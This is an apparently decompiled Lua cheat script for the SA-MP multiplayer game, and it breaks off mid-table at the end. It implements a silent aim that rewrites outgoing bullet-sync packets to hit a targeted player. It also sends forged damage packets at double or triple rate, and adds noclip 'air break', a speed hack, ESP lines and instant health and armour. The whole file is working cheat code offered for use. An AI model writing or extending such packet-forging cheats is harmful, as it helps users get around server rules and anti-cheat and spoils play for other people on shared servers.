
local _libsampevents = require('lib.samp.events')
local _mimgui = require('mimgui')
local _encoding = require('encoding')
local _inicfg = require('inicfg')
local _ffi = require('ffi')
local _sampfuncs = require('sampfuncs')
local _sampraknet = require('samp.raknet')

_encoding.default = 'CP1251'
u8 = _encoding.UTF8

local u8 = _mimgui.new.bool(false)
local u9 = 1
local u10 = false
local u11 = -1
local u12 = false
local u13 = nil
local u14 = _mimgui.new.bool(false)
local u15 = 'SilentAim.ini'
local v16 = {
    search = {
        canSee = true,
        radius = 100,
        ignoreCars = true,
        distance = 500,
        useWeaponRadius = true,
        useWeaponDistance = true,
        ignoreObj = true,
    },
    render = {
        line = true,
        circle = true,
        fpscircle = true,
        printString = true,
    },
    shoot = {
        misses = false,
        miss_ratio = 3,
        removeAmmo = false,
        doubledamage = false,
        tripledamage = false,
    },
}
local u17 = _inicfg.load(v16, u15)

_inicfg.save(u17, u15)

local u18 = {
    search = {
        canSee = _mimgui.new.bool(u17.search.canSee),
        radius = _mimgui.new.int(u17.search.radius),
        ignoreCars = _mimgui.new.bool(u17.search.ignoreCars),
        distance = _mimgui.new.int(u17.search.distance),
        useWeaponRadius = _mimgui.new.bool(u17.search.useWeaponRadius),
        useWeaponDistance = _mimgui.new.bool(u17.search.useWeaponDistance),
        ignoreObj = _mimgui.new.bool(u17.search.ignoreObj),
    },
    render = {
        line = _mimgui.new.bool(u17.render.line),
        circle = _mimgui.new.bool(u17.render.circle),
        fpscircle = _mimgui.new.bool(u17.render.fpscircle),
        printString = _mimgui.new.bool(u17.render.printString),
    },
    shoot = {
        misses = _mimgui.new.bool(u17.shoot.misses),
        miss_ratio = _mimgui.new.int(u17.shoot.miss_ratio),
        removeAmmo = _mimgui.new.bool(u17.shoot.removeAmmo),
        doubledamage = _mimgui.new.bool(u17.shoot.doubledamage),
        tripledamage = _mimgui.new.bool(u17.shoot.tripledamage),
    },
}
local u19 = _mimgui.new.bool(false)
local u20 = _mimgui.new.bool(false)
local u21 = false
local u22 = false
local u23 = _mimgui.new.float(0.3)
local u24 = {
    ativarfov = _mimgui.new.bool(false),
    alterarfov = _mimgui.new.float(60),
    SPEEDHACK = _mimgui.new.bool(false),
    esp_enabled = _mimgui.new.bool(false),
}
local u25 = {
    VELOCIDADESPEED = _mimgui.new.float(0.5),
}

renderCreateFont('Verdana', 12, 4, bit.bor(1, 4))

local u26 = false
local u27 = false
local u28 = false
local u29 = false
local u30 = false
local u31 = false
local u32 = _mimgui.new.bool(false)
local u33 = _mimgui.new.bool(false)
local u34 = 'none'

math.randomseed(os.time())

local u35, _ = getScreenResolution()

function getpx()
    local v36 = getCameraFov() or 1

    return u35 / 2 / v36 * u18.search.radius[0]
end

local function u39()
    if u13 then
        local v37, v38 = sampGetPlayerIdByCharHandle(u13)

        if v37 then
            u11 = v38
        end
    else
        u11 = -1
    end
end

function removeAccents(p40)
    local v41 = p40:upper()
    local v42, v43, v44 = pairs({
        ['\u{fffd}\u{e0}\u{e2}\u{e3}\u{e4}'] = 'A',
        ['\u{fffd}\u{e8}\u{ea}\u{eb}'] = 'E',
        ['\u{fffd}\u{ec}\u{ee}\u{ef}'] = 'I',
        ['\u{fffd}\u{f2}\u{f4}\u{f5}\u{f6}'] = 'O',
        ['\u{fffd}\u{f9}\u{fb}\u{fc}'] = 'U',
        ['\u{fffd}'] = 'C',
        ['\u{fffd}'] = 'N',
        ['\u{fffd}\u{c0}\u{c2}\u{c3}\u{c4}'] = 'A',
        ['\u{fffd}\u{c8}\u{ca}\u{cb}'] = 'E',
        ['\u{fffd}\u{cc}\u{ce}\u{cf}'] = 'I',
        ['\u{fffd}\u{d2}\u{d4}\u{d5}\u{d6}'] = 'O',
        ['\u{fffd}\u{d9}\u{db}\u{dc}'] = 'U',
        ['\u{fffd}'] = 'C',
        ['\u{fffd}'] = 'N',
    })

    while true do
        local v45

        v44, v45 = v42(v43, v44)

        if v44 == nil then
            break
        end

        local v46, v47, v48 = v44:gmatch('.')

        while true do
            v48 = v46(v47, v48)

            if v48 == nil then
                break
            end

            v41 = v41:gsub(v48, v45)
        end
    end

    return v41
end
function sendMessage(p49)
    sampAddChatMessage(removeAccents(p49), 4294967295)
end

_mimgui.OnFrame(function()
    return u8[0]
end, function()
    if u8[0] then
        local v50, v51 = getScreenResolution()

        _mimgui.SetNextWindowPos(_mimgui.ImVec2(v50 / 2, v51 / 2), _mimgui.Cond.FirstUseEver, _mimgui.ImVec2(0.5, 0.5))
        _mimgui.SetNextWindowSize(_mimgui.ImVec2(700, 500), _mimgui.Cond.FirstUseEver)

        if _mimgui.Begin('SILENT BOMDE DO RATO 2.0', u8) then
            _mimgui.BeginChild('Categories', _mimgui.ImVec2(-1, 60), true)

            local v52, v53, v54 = ipairs({
                {
                    name = 'SILENT AIM',
                },
                {
                    name = 'XITADINHO',
                },
            })
            local v55 = 155
            local v56 = 40

            while true do
                local v57

                v54, v57 = v52(v53, v54)

                if v54 == nil then
                    break
                end
                if v54 > 1 then
                    _mimgui.SameLine()
                end
                if _mimgui.Button(v57.name, _mimgui.ImVec2(v55, v56)) then
                    u9 = v54
                end
            end

            _mimgui.EndChild()
            _mimgui.SetCursorPos(_mimgui.ImVec2(10, 80))

            if _mimgui.BeginChild('Content##' .. u9, _mimgui.ImVec2(-1, -1), true) then
                _mimgui.Spacing()

                if u9 ~= 1 then
                    if u9 == 2 then
                        _mimgui.Separator()
                        _mimgui.Text(u8('XITADINHO'))

                        if _mimgui.Button(u8('PUXAR VIDA')) then
                            setCharHealth(PLAYER_PED, 100)
                            sendMessage('VIDA RESTAURADA')
                        end

                        _mimgui.SameLine()

                        if _mimgui.Button(u8('PUXAR COLETE')) then
                            addArmourToChar(PLAYER_PED, 100)
                            sendMessage('COLETE RESTAURADO')
                        end
                        if _mimgui.Checkbox(u8('AIR BREAK PEDESTRE'), u19) then
                            u21 = u19[0]
                            u32[0] = u21 or u22

                            sendMessage(u21 and 'AIR BREAK PEDESTRE ATIVADO' or 'AIR BREAK PEDESTRE DESATIVADO')

                            if not (u21 or isCharInAnyCar(PLAYER_PED)) then
                                freezeCharPosition(PLAYER_PED, false)
                                setCharCollision(PLAYER_PED, true)
                            end
                        end
                        if _mimgui.Checkbox(u8('AIR BREAK VEICULO'), u20) then
                            u22 = u20[0]
                            u32[0] = u21 or u22

                            sendMessage(u22 and 'AIR BREAK VEICULO ATIVADO' or 'AIR BREAK VEICULO DESATIVADO')

                            if not u22 and isCharInAnyCar(PLAYER_PED) then
                                local v58 = storeCarCharIsInNoSave(PLAYER_PED)

                                if doesVehicleExist(v58) then
                                    freezeCarPosition(v58, false)
                                    setCarCollision(v58, true)
                                end
                            end
                        end
                        if u21 or u22 then
                            _mimgui.SliderFloat(u8('VELOCIDADE AIRBREAK'), u23, 0.1, 2, '%.1f')
                        end
                        if _mimgui.Checkbox(u8('ESP LINHA'), u24.esp_enabled) then
                            sendMessage(u24.esp_enabled[0] and 'ESP LINHA ATIVADO' or 'ESP LINHA DESATIVADO')
                        end
                        if _mimgui.Checkbox(u8('SPEED HACK'), u24.SPEEDHACK) then
                            sendMessage(u24.SPEEDHACK[0] and 'SPEED HACK ATIVADO' or 'SPEED HACK DESATIVADO')
                        end
                        if u24.SPEEDHACK[0] then
                            _mimgui.SliderFloat(u8('VELOCIDADE'), u25.VELOCIDADESPEED, 0.5, 22, '%.1f')
                        end
                        if _mimgui.Checkbox(u8('FOV VISAO'), u24.ativarfov) then
                            sendMessage(u24.ativarfov[0] and 'FOV VISAO ATIVADO' or 'FOV VISAO DESATIVADO')
                        end
                        if u24.ativarfov[0] then
                            _mimgui.SliderFloat(u8('FOV'), u24.alterarfov, 0, 150, '%.1f')
                        end
                    end
                else
                    _mimgui.Separator()

                    if _mimgui.Button(u10 and u8('MOD LIGADO') or u8('MOD DESLIGADO'), _mimgui.ImVec2(-1, 30)) then
                        u10 = not u10

                        sendMessage(u10 and 'MOD ATIVADO' or 'MOD DESATIVADO')

                        if u10 then
                            lua_thread.create(function()
                                while u10 do
                                    wait(0)
                                    u39()
                                end
                            end)
                        end
                    end
                    if not u18.search.useWeaponDistance[0] and _mimgui.SliderInt(u8('DIST'), u18.search.distance, 1, 1000) then
                        u17.search.distance = u18.search.distance[0]

                        save()
                    end
                    if _mimgui.SliderInt(u8('FOV'), u18.search.radius, 1, 100) then
                        u17.search.radius = u18.search.radius[0]

                        save()
                    end
                    if _mimgui.Checkbox(u8('MOSTRAR LINHA'), u18.render.line) then
                        u17.render.line = u18.render.line[0]

                        save()
                    end
                    if _mimgui.Checkbox(u8('MOSTRAR FOV'), u18.render.circle) then
                        u17.render.circle = u18.render.circle[0]

                        save()
                    end
                    if _mimgui.Checkbox(u8('ALMENTAR DANO EM 2X'), u18.shoot.doubledamage) then
                        u17.shoot.doubledamage = u18.shoot.doubledamage[0]

                        save()
                    end
                    if _mimgui.Checkbox(u8('ALMENTAR DANO EM 3X'), u18.shoot.tripledamage) then
                        u17.shoot.tripledamage = u18.shoot.tripledamage[0]

                        save()
                    end
                end

                _mimgui.EndChild()
            end

            _mimgui.End()
        end
    end
end)
_mimgui.OnFrame(function()
    local v59 = u32[0]

    if v59 then
        v59 = not isGamePaused()
    end

    return v59
end, function()
    local _, v60 = getScreenResolution()

    _mimgui.SetNextWindowPos(_mimgui.ImVec2(50, v60 - 250), _mimgui.Cond.FirstUseEver)
    _mimgui.SetNextWindowSize(_mimgui.ImVec2(250, 200), _mimgui.Cond.FirstUseEver)

    if _mimgui.Begin('CONTROLES AIRBREAK', nil, _mimgui.WindowFlags.NoTitleBar) then
        _mimgui.SetCursorPos(_mimgui.ImVec2(10, 10))
        _mimgui.PushStyleColor(_mimgui.Col.FrameBg, u33[0] and _mimgui.ImVec4(0, 1, 0, 0.5) or _mimgui.ImVec4(1, 0, 0, 0.5))

        if _mimgui.Checkbox(u8('TRAVA'), u33) and not u33[0] then
            u34 = 'none'
        end

        _mimgui.PopStyleColor()
        _mimgui.SetCursorPos(_mimgui.ImVec2(90, 50))

        if _mimgui.Button(u8('FRENTE'), _mimgui.ImVec2(70, 50)) then
            if u33[0] then
                u34 = u34 == 'forward' and 'none' or 'forward'
            else
                u26 = _mimgui.IsItemActive()
            end
        elseif not u33[0] then
            u26 = false
        end

        _mimgui.SetCursorPos(_mimgui.ImVec2(10, 110))

        if _mimgui.Button(u8('ESQUERDA'), _mimgui.ImVec2(70, 50)) then
            if u33[0] then
                u34 = u34 == 'left' and 'none' or 'left'
            else
                u28 = _mimgui.IsItemActive()
            end
        elseif not u33[0] then
            u28 = false
        end

        _mimgui.SameLine()

        if _mimgui.Button(u8('TRAS'), _mimgui.ImVec2(70, 50)) then
            if u33[0] then
                u34 = u34 == 'backward' and 'none' or 'backward'
            else
                u27 = _mimgui.IsItemActive()
            end
        elseif not u33[0] then
            u27 = false
        end

        _mimgui.SameLine()

        if _mimgui.Button(u8('DIREITA'), _mimgui.ImVec2(70, 50)) then
            if u33[0] then
                u34 = u34 == 'right' and 'none' or 'right'
            else
                u29 = _mimgui.IsItemActive()
            end
        elseif not u33[0] then
            u29 = false
        end

        _mimgui.SetCursorPos(_mimgui.ImVec2(10, 170))

        if _mimgui.Button(u8('SUBIR'), _mimgui.ImVec2(80, 50)) then
            if u33[0] then
                u34 = u34 == 'up' and 'none' or 'up'
            else
                u30 = _mimgui.IsItemActive()
            end
        elseif not u33[0] then
            u30 = false
        end

        _mimgui.SameLine()

        if _mimgui.Button(u8('DESCER'), _mimgui.ImVec2(80, 50)) then
            if u33[0] then
                u34 = u34 == 'down' and 'none' or 'down'
            else
                u31 = _mimgui.IsItemActive()
            end
        elseif not u33[0] then
            u31 = false
        end

        _mimgui.End()
    end
end)

function save()
    _inicfg.save(u17, u15)
end

local u61 = {
    {
        id = 22,
        delay = 160,
        dmg = 8.25,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 23,
        delay = 120,
        dmg = 13.2,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 24,
        delay = 800,
        dmg = 46.2,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 25,
        delay = 800,
        dmg = 3.3,
        distance = 40,
        camMode = 53,
        weaponState = 1,
    },
    {
        id = 26,
        delay = 120,
        dmg = 3.3,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 27,
        delay = 120,
        dmg = 4.95,
        distance = 40,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 28,
        delay = 50,
        dmg = 6.6,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 29,
        delay = 90,
        dmg = 8.25,
        distance = 45,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 30,
        delay = 90,
        dmg = 9.9,
        distance = 70,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 31,
        delay = 90,
        dmg = 9.9,
        distance = 90,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 32,
        delay = 70,
        dmg = 6.6,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 33,
        delay = 800,
        dmg = 24.75,
        distance = 100,
        camMode = 53,
        weaponState = 1,
    },
    {
        id = 34,
        delay = 900,
        dmg = 41.25,
        distance = 320,
        camMode = 7,
        weaponState = 1,
    },
    {
        id = 38,
        delay = 20,
        dmg = 46.2,
        distance = 75,
        camMode = 53,
        weaponState = 2,
    },
}

function getWeaponInfoById(p62)
    local v63, v64, v65 = pairs(u61)

    while true do
        local v66

        v65, v66 = v63(v64, v65)

        if v65 == nil then
            break
        end
        if v66.id == p62 then
            return v66
        end
    end

    return nil
end
function rand()
    return math.random(-50, 50) / 100
end
function getMyId()
    return select(2, sampGetPlayerIdByCharHandle(PLAYER_PED))
end
function _libsampevents.onSendBulletSync(p67)
    if u10 then
        local v68, v69, v70 = pcall(sampGetCharHandleBySampPlayerId, u11)

        if v68 and (v69 and v70) then
            local v71, u72, u73, u74 = pcall(getCharCoordinates, PLAYER_PED)
            local v75, u76, u77, u78 = pcall(getCharCoordinates, v70)

            if v71 and (v75 and (u72 and (u76 and not pcall(function()
                local u79 = isLineOfSightClear(u76, u77, u78, u72, u73, u74, not u18.search.ignoreObj[0], not u18.search.ignoreCars[0], false, not u18.search.ignoreObj[0]) and getWeaponInfoById(getCurrentCharWeapon(PLAYER_PED))

                if u79 then
                    lua_thread.create(function()
                        if p67.targetType ~= 1 then
                            p67.targetType = 1
                            p67.targetId = u11
                            p67.center = {
                                x = rand(),
                                y = rand(),
                                z = rand(),
                            }
                            p67.target = {
                                x = u76 + rand(),
                                y = u77 + rand(),
                                z = u78 + rand(),
                            }

                            if u18.shoot.removeAmmo[0] then
                                addAmmoToChar(PLAYER_PED, getCurrentCharWeapon(PLAYER_PED), -1)
                            end
                            if not u12 then
                                sampSendGiveDamage(u11, u79.dmg, getCurrentCharWeapon(PLAYER_PED), 9)

                                if u18.shoot.doubledamage[0] then
                                    sampSendGiveDamage(u11, u79.dmg, getCurrentCharWeapon(PLAYER_PED), 9)
                                end
                                if u18.shoot.tripledamage[0] then
                                    sampSendGiveDamage(u11, u79.dmg, getCurrentCharWeapon(PLAYER_PED), 9)
                                end
                            end
                        end
                    end)
                end
            end)))) then
                sendMessage('ERRO NO SILENT AIM')
            end
        end
    end
end
function _libsampevents.onSendAimSync(p80)
    if u10 and u14[0] then
        camX = p80.camPos.x
        camY = p80.camPos.y
        camZ = p80.camPos.z
        frontX = p80.camFront.x
        frontY = p80.camFront.y
        frontZ = p80.camFront.z

        local v81, v82, v83 = pcall(sampGetCharHandleBySampPlayerId, u11)

        if v81 and (v82 and v83) then
            local v84, u85, u86, u87 = pcall(getCharCoordinates, PLAYER_PED)
            local v88, u89, u90, u91 = pcall(getCharCoordinates, v83)

            if v84 and (v88 and (u85 and (u89 and not pcall(function()
                if isLineOfSightClear(u89, u90, u91, u85, u86, u87, not u18.search.ignoreObj[0], not u18.search.ignoreCars[0], false, not u18.search.ignoreObj[0]) then
                    local v92 = u89 - u85
                    local v93 = u90 - u86
                    local v94 = u91 - u87

                    if math.sqrt(v92 * v92 + v93 * v93 + v94 * v94) <= u18.search.radius[0] and u18.shoot.removeAmmo[0] then
                        setCharWeaponAmmo(PLAYER_PED, 0, 0)
                    end
                end
            end)))) then
                sendMessage('ERRO NO AIM SYNC')
            end
        end
    end
end

_mimgui.OnFrame(function()
    local v95 = u10

    if v95 then
        v95 = not isGamePaused()
    end

    return v95
end, function(p96)
    p96.HideCursor = true

    local v97, v98 = getScreenResolution()

    if isCharOnFoot(PLAYER_PED) then
        local v99 = _mimgui.ColorConvertFloat4ToU32(_mimgui.ImVec4(1, 0, 0, 0.8))

        if u18.render.circle[0] then
            _mimgui.GetBackgroundDrawList():AddCircle(_mimgui.ImVec2(v97 / 2, v98 / 2.5), getpx(), v99, 128, 3)
        end

        local v100 = getAllChars()
        local v101 = true

        if #v100 > 0 then
            local v102, v103, v104 = pairs(v100)

            while true do
                local v105

                v104, v105 = v102(v103, v104)

                if v104 == nil then
                    break
                end
                if isCharOnFoot(PLAYER_PED) and v100[v104] ~= PLAYER_PED then
                    local v106, v107 = sampGetPlayerIdByCharHandle(v100[v104])

                    if v106 then
                        local v108, v109, v110 = getCharCoordinates(v100[v104])
                        local v111, v112 = convert3DCoordsToScreen(v108, v109, v110)
                        local v113, v114, v115 = getCharCoordinates(PLAYER_PED)
                        local v116 = v97 / 2
                        local v117 = v98 / 2.5
                        local v118 = math.abs(v111 - v116)
                        local v119 = math.abs(v112 - v117)
                        local v120 = math.sqrt(v118 ^ 2 + v119 ^ 2)
                        local v121 = getWeaponInfoById(getCurrentCharWeapon(PLAYER_PED))

                        if v121 and (v120 <= getpx() and isCharOnScreen(v100[v104])) then
                            if u18.search.useWeaponDistance[0] and getDistanceBetweenCoords3d(v113, v114, v115, v108, v109, v110) <= v121.distance then
                                if u18.render.line[0] then
                                    _mimgui.GetBackgroundDrawList():AddLine(_mimgui.ImVec2(v116, v117), _mimgui.ImVec2(v111, v112), v99, 2)
                                    _mimgui.GetBackgroundDrawList():AddCircle(_mimgui.ImVec2(v111, v112), 3, v99, 128, 3)
                                end

                                u11 = v107
                                v101 = false
                                u13 = v100[v104]

                                break
                            end
                            if not u18.search.useWeaponDistance[0] and getDistanceBetweenCoords3d(v113, v114, v115, v108, v109, v110) <= u18.search.distance[0] then
                                if u18.render.line[0] then
                                    _mimgui.GetBackgroundDrawList():AddLine(_mimgui.ImVec2(v116, v117), _mimgui.ImVec2(v111, v112), v99, 2)
                                    _mimgui.GetBackgroundDrawList():AddCircle(_mimgui.ImVec2(v111, v112), 3, v99, 128, 3)
                                end

                                u11 = v107
                                v101 = false
                                u13 = v100[v104]

                                break
                            end
                        end
                    end
                end
            end
        end
        if v101 then
            u13 = nil
            u11 = -1
        end
    end
end)
_mimgui.OnFrame(function()
    local v122 = u24.esp_enabled[0]

    if v122 then
        v122 = not isGamePaused()
    end

    return v122
end, function()
    local v123, v124 = getScreenResolution()
    local v125 = _mimgui.ColorConvertFloat4ToU32(_mimgui.ImVec4(1, 0, 0, 0.8))
    local v126 = getAllChars()
    local v127, v128, v129 = pairs(v126)

    while true do
        local v130

        v129, v130 = v127(v128, v129)

        if v129 == nil then
            break
        end
        if v130 ~= PLAYER_PED then
            local v131, _ = sampGetPlayerIdByCharHandle(v130)

            if v131 then
                local v132, v133, v134 = getCharCoordinates(v130)
                local v135, v136 = convert3DCoordsToScreen(v132, v133, v134)
                local _, _, _ = getCharCoordinates(PLAYER_PED)
                local v137 = v123 / 2
                local v138 = v124 / 2.5

                if isCharOnScreen(v130) then
                    _mimgui.GetBackgroundDrawList():AddLine(_mimgui.ImVec2(v137, v138), _mimgui.ImVec2(v135, v136), v125, 2)
                    _mimgui.GetBackgroundDrawList():AddCircle(_mimgui.ImVec2(v135, v136), 3, v125, 128, 3)
                end
            end
        end
    end
end)

function processPedAirBrake()
    if u21 then
        if isCharInAnyCar(PLAYER_PED) then
            return
        else
            local v139, v140, v141 = getCharCoordinates(PLAYER_PED)

            if v139 then
                local v142 = getCharHeading(PLAYER_PED)
                local v143 = u23[0]

                if u33[0] then
                    if u34 ~= 'forward' then
                        if u34 ~= 'backward' then
                            if u34 ~= 'left' then
                                if u34 ~= 'right' then
                                    if u34 ~= 'up' then
                                        if u34 == 'down' then
                                            v141 = v141 - v143
                                        end
                                    else
                                        v141 = v141 + v143
                                    end
                                else
                                    v139 = v139 - math.cos(math.rad(-v142)) * v143
                                    v140 = v140 + math.sin(math.rad(-v142)) * v143
                                end
                            else
                                v139 = v139 + math.cos(math.rad(-v142)) * v143
                                v140 = v140 - math.sin(math.rad(-v142)) * v143
                            end
                        else
                            v139 = v139 - math.sin(math.rad(-v142)) * v143
                            v140 = v140 - math.cos(math.rad(-v142)) * v143
                        end
                    else
                        v139 = v139 + math.sin(math.rad(-v142)) * v143
                        v140 = v140 + math.cos(math.rad(-v142)) * v143
                    end
                else
                    if u26 then
                        v139 = v139 + math.sin(math.rad(-v142)) * v143
                        v140 = v140 + math.cos(math.rad(-v142)) * v143
                    end
                    if u27 then
                        v139 = v139 - math.sin(math.rad(-v142)) * v143
                        v140 = v140 - math.cos(math.rad(-v142)) * v143
                    end
                    if u28 then
                        v139 = v139 + math.cos(math.rad(-v142)) * v143
                        v140 = v140 - math.sin(math.rad(-v142)) * v143
                    end
                    if u29 then
                        v139 = v139 - math.cos(math.rad(-v142)) * v143
                        v140 = v140 + math.sin(math.rad(-v142)) * v143
                    end
                    if u30 then
                        v141 = v141 + v143
                    end
                    if u31 then
                        v141 = v141 - v143
                    end
                end

                pcall(setCharCoordinatesNoOffset, PLAYER_PED, v139, v140, v141)
            end
        end
    else
        return
    end
end
function processCarAirBrake()
    if u22 then
        if isCharInAnyCar(PLAYER_PED) then
            local v144 = storeCarCharIsInNoSave(PLAYER_PED)

            if doesVehicleExist(v144) then
                local v145, v146, v147 = getCharCoordinates(PLAYER_PED)

                if v145 then
                    local v148 = getCharHeading(PLAYER_PED)
                    local v149 = u23[0]

                    if u33[0] then
                        if u34 ~= 'forward' then
                            if u34 ~= 'backward' then
                                if u34 ~= 'left' then
                                    if u34 ~= 'right' then
                                        if u34 ~= 'up' then
                                            if u34 == 'down' then
                                                v147 = v147 - v149
                                            end
                                        else
                                            v147 = v147 + v149
                                        end
                                    else
                                        v145 = v145 - math.cos(math.rad(-v148)) * v149
                                        v146 = v146 + math.sin(math.rad(-v148)) * v149
                                    end
                                else
                                    v145 = v145 + math.cos(math.rad(-v148)) * v149
                                    v146 = v146 - math.sin(math.rad(-v148)) * v149
                                end
                            else
                                v145 = v145 - math.sin(math.rad(-v148)) * v149
                                v146 = v146 - math.cos(math.rad(-v148)) * v149
                            end
                        else
                            v145 = v145 + math.sin(math.rad(-v148)) * v149
                            v146 = v146 + math.cos(math.rad(-v148)) * v149
                        end
                    else
                        if u26 then
                            v145 = v145 + math.sin(math.rad(-v148)) * v149
                            v146 = v146 + math.cos(math.rad(-v148)) * v149
                        end
                        if u27 then
                            v145 = v145 - math.sin(math.rad(-v148)) * v149
                            v146 = v146 - math.cos(math.rad(-v148)) * v149
                        end
                        if u28 then
                            v145 = v145 + math.cos(math.rad(-v148)) * v149
                            v146 = v146 - math.sin(math.rad(-v148)) * v149
                        end
                        if u29 then
                            v145 = v145 - math.cos(math.rad(-v148)) * v149
                            v146 = v146 + math.sin(math.rad(-v148)) * v149
                        end
                        if u30 then
                            v147 = v147 + v149
                        end
                        if u31 then
                            v147 = v147 - v149
                        end
                    end

                    pcall(setCharCoordinates, PLAYER_PED, v145, v146, v147)
                    pcall(setCarHeading, v144, v148)
                end
            else
                return
            end
        else
            return
        end
    else
        return
    end
end
function main()
    while not isSampAvailable() do
        wait(0)
    end

    sampRegisterChatCommand('bdr', function()
        u8[0] = not u8[0]
    end)

    while true do
        wait(0)

        if u24.ativarfov[0] then
            pcall(cameraSetLerpFov, u24.alterarfov[0], 1, 1000, true)
        end
        if u24.SPEEDHACK[0] then
            local v150, v151, v152 = ipairs({
                'WALK_PLAYER',
                'GUNCROUCHFWD',
                'GUNCROUCHBWD',
                'GUNMOVE_BWD',
                'GUNMOVE_FWD',
                'GUNMOVE_L',
                'GUNMOVE_R',
                'RUN_GANG2',
                'JOG_FEMALEA',
                'JOG_MALEA',
                'RUN_CIVI',
                'RUN_CSAW',
                'RUN_PLAYER',
                'RUN_FAT',
                'RUN_FATOLD',
                'RUN_ROCKET',
                'RUN_WUZI',
                'SPRINT_WUZI',
                'WALK_ARMED',
                'WALK_CIVI',
                'WALK_CSAW',
                'WALK_DRUNK',
                'WALK_FAT',
                'WALK_FATOLD',
                'WALK_GANG2',
                'WALK_SHUFFLE',
                'WALK_START',
                'WALK_START_ARMED',
                'WALK_START_CSAW',
                'WALK_START_ROCKET',
                'WALK_WUZI',
                'WOMAN_WALKBUSY',
                'WOMAN_WALKFATOLD',
                'WOMAN_WALKNORM',
                'WOMAN_WALKOLD',
                'WOMAN_RUNFATOLD',
                'WOMAN_WALKPRO',
                'WOMAN_WALKSEXY',
                'WOMAN_WALKSHOP',
                'RUN_1ARM',
                'RUN_ARMED',
                'WALK_ROCKET',
                'CLIMB_IDLE',
                'MUSCLESPRINT',
                'CLIMB_PULL',
                'CLIMB_STAND',
                'CLIMB_STAND_FINISH',
                'SWIM_BREAST',
                'SWIM_CRAWL',
                'SWIM_DIVE_UNDER',
                'SWIM_GLIDE',
                'MUSCLERUN',
                'WOMAN_RUN',
                'WOMAN_RUNBUSY',
                'WOMAN_RUNPANIC',
                'WOMAN_RUNSEXY',
                'SPRINT_CIVI',
                'SPRINT_PANIC',
                'SWAT_RUN',
                'FATSPRINT',
            })

            while true do
                local v153

                v152, v153 = v150(v151, v152)

                if v152 == nil then
                    break
                end

                pcall(setCharAnimSpeed, PLAYER_PED, v153, u25.VELOCIDADESPEED[0])
            end
        end
        if u21 then
            freezeCharPosition(PLAYER_PED, true)
            setCharCollision(PLAYER_PED, false)
            processPedAirBrake()
        elseif not isCharInAnyCar(PLAYER_PED) then
            freezeCharPosition(PLAYER_PED, false)
            setCharCollision(PLAYER_PED, true)
        end
        if isCharInAnyCar(PLAYER_PED) then
            if u22 then
                local v154 = storeCarCharIsInNoSave(PLAYER_PED)

                if doesVehicleExist(v154) then
                    freezeCarPosition(v154, true)
                    setCarCollision(v154, false)
                    processCarAirBrake()
                end
            else
                local v155 = storeCarCharIsInNoSave(PLAYER_PED)

                if v155 and doesVehicleExist(v155) then
                    freezeCarPosition(v155, false)
                    setCarCollision(v155, true)
                end
            end
        end
    end
end

_mimgui.OnInitialize(function()
    _mimgui.GetIO().IniFilename = nil

    local v156 = _mimgui.ImFontConfig()

    v156.MergeMode = true
    v156.PixelSnapH = true

    theme()
end)

function theme()
    _mimgui.SwitchContext()

    local v157 = _mimgui.GetStyle()
    local _ = v157.Colors

    v157.WindowPadding = _mimgui.ImVec2(8, 8)
    v157.WindowRounding = 6
    v157.ChildRounding = 5
    v157.FramePadding = _mimgui.ImVec2(5, 3)
    v157.FrameRounding = 3
    v157.ItemSpacing = _mimgui.ImVec2(5, 4)
    v157.ItemInnerSpacing = _mimgui.ImVec2(4, 4)
    v157.IndentSpacing = 21
    v157.ScrollbarSize = 10
    v157.ScrollbarRounding = 13
    v157.GrabMinSize = 8
    v157.GrabRounding = 1
    v157.WindowTitleAlign = _mimgui.ImVec2(0.5, 0.5)
    v157.ButtonTextAlign = _mimgui.ImVec2(0.5, 0.5)

    _mimgui.PushStyleColor(_mimgui.Col.WindowBg, _mimgui.ImVec4(0, 0, 0, 0.5))
    _mimgui.PushStyleColor(_mimgui.Col.Border, _mimgui.ImVec4(0, 0, 0, 1))
    _mimgui.PushStyleColor(_mimgui.Col.TitleBg, _mimgui.ImVec4(0, 0, 0, 0.5))
    _mimgui.PushStyleColor(_mimgui.Col.TitleBgActive, _mimgui.ImVec4(0, 0, 0, 0.5))
    _mimgui.PushStyleColor(_mimgui.Col.TitleBgCollapsed, _mimgui.ImVec4(0, 0, 0, 0.5))
    _mimgui.PushStyleColor(_mimgui.Col.Button, _mimgui.ImVec4(1, 0, 0, 1))
    _mimgui.PushStyleColor(_mimgui.Col.ButtonHovered, _mimgui.ImVec4(1, 0.2, 0.2, 1))
    _mimgui.PushStyleColor(_mimgui.Col.CheckMark, _mimgui.ImVec4(1, 0, 0, 1))
    _mimgui.PushStyleColor(_mimgui.Col.SliderGrab, _mimgui.ImVec4(1, 0, 0, 1))
    _mimgui.PushStyleColor(_mimgui.Col.SliderGrabActive, _mimgui.ImVec4(1, 0.2, 0.2, 1))
    _mimgui.PushStyleColor(_mimgui.Col.FrameBg, _mimgui.ImVec4(0.1, 0.1, 0.1, 1))
end
function vect3_length(p158, p159, p160)
    return math.sqrt(p158 * p158 + p159 * p159 + p160 * p160)
end
function samp_create_sync_data(p161, p162)
    local v163 = p162 or true
    local u164 = ({
        player = {
            'PlayerSyncData',
            _sampraknet.PACKET.PLAYER_SYNC,
            sampStorePlayerOnfootData,
        },
        vehicle = {
            'VehicleSyncData',
            _sampraknet.PACKET.VEHICLE_SYNC,
            sampStorePlayerIncarData,
        },
        passenger = {
            'PassengerSyncData',
            _sampraknet.PACKET.PASSENGER_SYNC,
            sampStorePlayerPassengerData,
        },
        aim = {
            'AimSyncData',
            _sampraknet.PACKET.AIM_SYNC,
            sampStorePlayerAimData,
        },
        trailer = {
            'TrailerSyncData',
            _sampraknet.PACKET.TRAILER_SYNC,
            sampStorePlayerTrailerData,
        },
        unoccupied = {
            'UnoccupiedSyncData',
            _sampraknet.PACKET.UNOCCUPIED_SYNC,
            nil,
        },
        bullet = {
            'BulletSyncData',
            _sampraknet.PACKET.BULLET_SYNC,
            nil,
        },
        spectator = {
